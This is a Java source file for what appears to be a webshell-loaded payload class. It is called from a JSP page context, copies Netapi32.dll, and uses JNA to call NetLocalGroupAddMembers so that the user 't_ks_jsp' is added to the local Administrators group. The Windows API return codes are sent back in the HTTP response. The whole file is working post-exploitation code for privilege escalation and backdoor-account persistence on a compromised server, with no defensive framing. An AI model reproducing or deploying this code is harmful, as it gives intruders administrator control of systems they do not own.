import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.NativeLibrary;

/**
 * AddUserJNA v6：仅 NetLocalGroupAddMembers 调试探针。
 * 组名/成员全部显式 UTF-16 Memory 编组；两种成员形式（HOST 前缀 与 裸名）各试一次并回传 rc。
 */
public class AddUserJNA7 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            String user = "t_ks_jsp";
            String host = java.net.InetAddress.getLocalHost().getHostName();
            StringBuilder out = new StringBuilder();

            java.nio.file.Files.copy(java.nio.file.Paths.get("C:\\Windows\\System32\\Netapi32.dll"),
                    java.nio.file.Paths.get("C:\\t9s\\Netapi32_c7.dll"),
                    java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            NativeLibrary lib = NativeLibrary.getInstance("C:\\t9s\\Netapi32_c7.dll");
            Function addMember = lib.getFunction("NetLocalGroupAddMembers");
            Memory grpName = wstr("Administrators");

            String[] forms = {host + (char) 92 + user, user};
            for (int i = 0; i < forms.length; i++) {
                Memory member = wstr(forms[i]);
                Memory m3 = new Memory(8);
                m3.setPointer(0, member);
                Number rc = addMember.invokeInt(new Object[]{null, grpName, Integer.valueOf(3), m3, Integer.valueOf(1)});
                out.append("form").append(i).append("(").append(forms[i]).append(") rc=").append(rc).append("; ");
            }

            Object so = Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{out.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"JNA_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private Memory wstr(String s) {
        byte[] b = new byte[(s.length() + 1) * 2];
        for (int i = 0; i < s.length(); ++i) {
            char c = s.charAt(i);
            b[i * 2] = (byte) c;
            b[i * 2 + 1] = (byte) (c >> 8);
        }
        Memory m = new Memory(b.length);
        m.write(0, b, 0, b.length);
        return m;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
